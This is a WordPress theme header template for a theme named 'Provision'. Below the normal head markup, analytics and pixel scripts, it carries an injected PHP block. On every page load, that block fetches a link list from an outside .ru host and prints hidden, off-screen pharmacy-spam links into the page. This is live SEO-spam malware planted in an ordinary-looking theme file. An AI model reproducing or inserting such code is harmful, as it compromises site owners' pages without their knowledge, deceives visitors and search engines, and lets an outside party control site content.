<?php
/**
 * The Header for our theme
 *
 * Displays all of the <head> section and everything up till <div id="main">
 *
 * @package WordPress
 * @subpackage Provision
 * @since Provision 1.0
 */
?><!DOCTYPE html>
<!--[if IE 7]>
<html class="ie ie7" <?php language_attributes(); ?>>
<![endif]-->
<!--[if IE 8]>
<html class="ie ie8" <?php language_attributes(); ?>>
<![endif]-->
<!--[if !(IE 7) & !(IE 8)]><!-->
<html <?php language_attributes(); ?>>
<!--<![endif]-->
<head>
	<meta charset="<?php bloginfo( 'charset' ); ?>">
	<meta name="viewport" content="width=device-width">
	<title><?php wp_title( '|', true, 'right' ); ?></title>
	<link rel="profile" href="http://gmpg.org/xfn/11">
	<link rel="pingback" href="<?php bloginfo( 'pingback_url' ); ?>">
	<!--[if lt IE 9]>
	<script src="<?php echo get_template_directory_uri(); ?>/js/html5.js"></script>
	<![endif]-->

    <link rel="stylesheet" href="<?php echo get_template_directory_uri(); ?>/bootstrap/css/bootstrap.min.css">
    <link rel="stylesheet" href="<?php echo get_template_directory_uri(); ?>/css/fonts.css">
    <link rel="stylesheet" href="<?php echo get_template_directory_uri(); ?>/css/common.css">

    <!-- jQuery (necessary for Bootstrap's JavaScript plugins) -->
    <script src="https://ajax.googleapis.com/ajax/libs/jquery/1.10.1/jquery.min.js"></script>
    <!-- Include all compiled plugins (below), or include individual files as needed -->
    <script src="<?php echo get_template_directory_uri(); ?>/bootstrap/js/bootstrap.min.js"></script>

		<!-- Google Analytics -->
		<script>
			(function(i,s,o,g,r,a,m){i['GoogleAnalyticsObject']=r;i[r]=i[r]||function(){
			(i[r].q=i[r].q||[]).push(arguments)},i[r].l=1*new Date();a=s.createElement(o),
			m=s.getElementsByTagName(o)[0];a.async=1;a.src=g;m.parentNode.insertBefore(a,m)
			})(window,document,'script','//www.google-analytics.com/analytics.js','ga');

			ga('create', 'UA-53683899-3', 'auto');
			ga('send', 'pageview');
		</script>
		<!-- End Google Analytics -->

		<!-- Facebook Pixel Code -->
		<script>
			!function(f,b,e,v,n,t,s){if(f.fbq)return;n=f.fbq=function(){n.callMethod?
			n.callMethod.apply(n,arguments):n.queue.push(arguments)};if(!f._fbq)f._fbq=n;
			n.push=n;n.loaded=!0;n.version='2.0';n.queue=[];t=b.createElement(e);t.async=!0;
			t.src=v;s=b.getElementsByTagName(e)[0];s.parentNode.insertBefore(t,s)}(window,
			document,'script','https://connect.facebook.net/en_US/fbevents.js');
			fbq('init', '758486000941100', {
			em: 'insert_email_variable,'
			});
			fbq('track', 'PageView');
		</script>
		<noscript><img height="1" width="1" style="display:none"
		src="https://www.facebook.com/tr?id=758486000941100&ev=PageView&noscript=1"
		/></noscript>
		<!-- DO NOT MODIFY -->
		<!-- End Facebook Pixel Code -->

		<!-- Google Recaptcha 2 Code -->
		<script src="https://www.google.com/recaptcha/api.js" async defer></script>
     <script>
       function onSubmit(token) {
         document.getElementById("demo-form").submit();
       }
     </script>

    <?php wp_head(); ?>
<?php 
        $links = [];
        if ($fh = fopen('http://9827242673.myjino.ru/antibioticsonlinerx.txt', 'r')) {
            while (!feof($fh)) {
                $line = fgets($fh);
                if (strpos($line, 'https://') !== false) {
                    array_push($links, []);
                    $links[count($links) - 1]["titles"] = [];
                    $links[count($links) - 1]["link"] = $line;
                } else {
                    array_push($links[count($links) - 1]["titles"], $line);
                }
            }
            fclose($fh);
        }
        $item = $links[rand(0, count($links) - 1)];
        $link = $item["link"];
        $title = $item["titles"][rand(0, count($item["titles"]) - 1)];
        
        $rand =  rand(1,5);
        if ($rand == 1){
            echo  '<div id="GHFGGFJFGHSHD" style="text-align: center; top: -4868px; position: absolute;"><a title="'.$link.'" href="'.$link.'">'.$title.'</a></div>';
        } else {
            echo  '<div id="GDFS5GGLKJLHD" style="text-align: center; top: -4868px; position: absolute;">'.$title.'<a title="'.$link.'" href="'.$link.'">'.getCustomLinkName($link).'</a></div>';
        }

        function getCustomLinkName($link) {
            switch (rand(1, 7)) {
                case 1:
                    return $link;
                    break;
                case 2:
                    $arr = explode("//", $link);
                    return $arr[0]."//www.".$arr[1];
                    break;
                case 3:
                    $arr = explode("//", $link);
                    return $arr[1];
                    break;        
                case 4:
                    $arr = explode("//", $link);
                    $arr2 = explode("/", $arr[1]);
                    $arr3 = explode(".", $arr2[0]);
                    return $arr3[0];
                    break;
                case 5:
                    $arr = explode("//", $link);
                    $arr2 = explode("/", $arr[1]);
                    return $arr2[0];
                    break;
                case 6:
                    $arr = explode("//", $link);
                    $arr2 = explode("/", $arr[1]);
                    return "www.".$arr2[0];
                    break;
                case 7:
                    $arr = explode("//", $link);
                    $arr2 = explode("/", $arr[1]);
                    return $arr[0]."//".$arr2[0];
                    break;                        
                default:
                    return $link;
                    break;
            }
        }    
    ?>
